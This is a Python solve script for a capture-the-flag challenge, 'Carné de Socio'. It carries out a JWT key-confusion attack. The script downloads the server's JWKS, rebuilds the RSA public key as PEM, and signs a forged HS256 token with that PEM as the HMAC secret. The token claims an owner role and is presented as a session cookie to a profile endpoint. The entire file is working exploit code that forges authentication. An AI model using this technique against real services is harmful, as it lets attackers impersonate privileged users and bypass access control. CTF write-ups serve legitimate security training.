#!/usr/bin/env python3
"""Solve Carné de Socio (TH #40) — RS256 -> HS256 key confusion.

Stdlib only. Usage: python3 solve.py
"""
import base64
import hashlib
import hmac
import json
import sys
import urllib.request

HOST = "http://chals.tropicalhunters.com:9013"
TARGET = {
    "correo": "dona.chepa@sodalanegra.test",
    "rol": "dueña",
}
ISSUER = HOST


def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).decode().rstrip("=")


def b64url_decode(s: str) -> bytes:
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def get(path: str, cookie: str | None = None) -> tuple[int, bytes]:
    req = urllib.request.Request(HOST + path)
    if cookie:
        req.add_header("Cookie", cookie)
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


# --- DER helpers to rebuild the public key PEM from the JWKS ----------------
def der_len(n: int) -> bytes:
    if n < 0x80:
        return bytes([n])
    body = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(body)]) + body


def der(tag: int, body: bytes) -> bytes:
    return bytes([tag]) + der_len(len(body)) + body


def der_int(i: int) -> bytes:
    body = i.to_bytes((i.bit_length() + 7) // 8, "big") or b"\x00"
    if body[0] & 0x80:  # positive integers keep a leading 0x00
        body = b"\x00" + body
    return der(0x02, body)


def jwk_to_pem(jwk: dict) -> str:
    n = int.from_bytes(b64url_decode(jwk["n"]), "big")
    e = int.from_bytes(b64url_decode(jwk["e"]), "big")
    rsa_pub = der(0x30, der_int(n) + der_int(e))
    alg_id = der(0x30, der(0x06, bytes.fromhex("2a864886f70d010101")) + der(0x05, b""))
    spki = der(0x30, alg_id + der(0x03, b"\x00" + rsa_pub))
    b64 = base64.encodebytes(spki).decode().replace("\n", "")
    lines = [b64[i : i + 64] for i in range(0, len(b64), 64)]
    return "-----BEGIN PUBLIC KEY-----\n" + "\n".join(lines) + "\n-----END PUBLIC KEY-----\n"


def main() -> int:
    # 1) JWKS (advertised by /.well-known/openid-configuration -> jwks_uri)
    status, body = get("/oauth/jwks")
    if status != 200:
        print(f"JWKS: HTTP {status}", file=sys.stderr)
        return 1
    jwk = json.loads(body)["keys"][0]
    pem = jwk_to_pem(jwk)

    # 2) Forge an HS256 token signed with the public PEM as HMAC secret
    header = b64url(json.dumps({"typ": "JWT", "alg": "HS256", "kid": jwk["kid"]}).encode())
    payload = b64url(json.dumps({"iss": ISSUER, "data": TARGET, "iat": 0}).encode())
    msg = f"{header}.{payload}".encode()
    sig = b64url(hmac.new(pem.encode(), msg, hashlib.sha256).digest())
    token = f"{header}.{payload}.{sig}"

    # 3) Present the forged carné
    status, body = get("/api/perfil", cookie="soda_carne=" + token)
    if status != 200:
        print(f"perfil: HTTP {status} {body[:200]!r}", file=sys.stderr)
        return 1
    perfil = json.loads(body)
    print(perfil["mensaje"])
    return 0


if __name__ == "__main__":
    sys.exit(main())
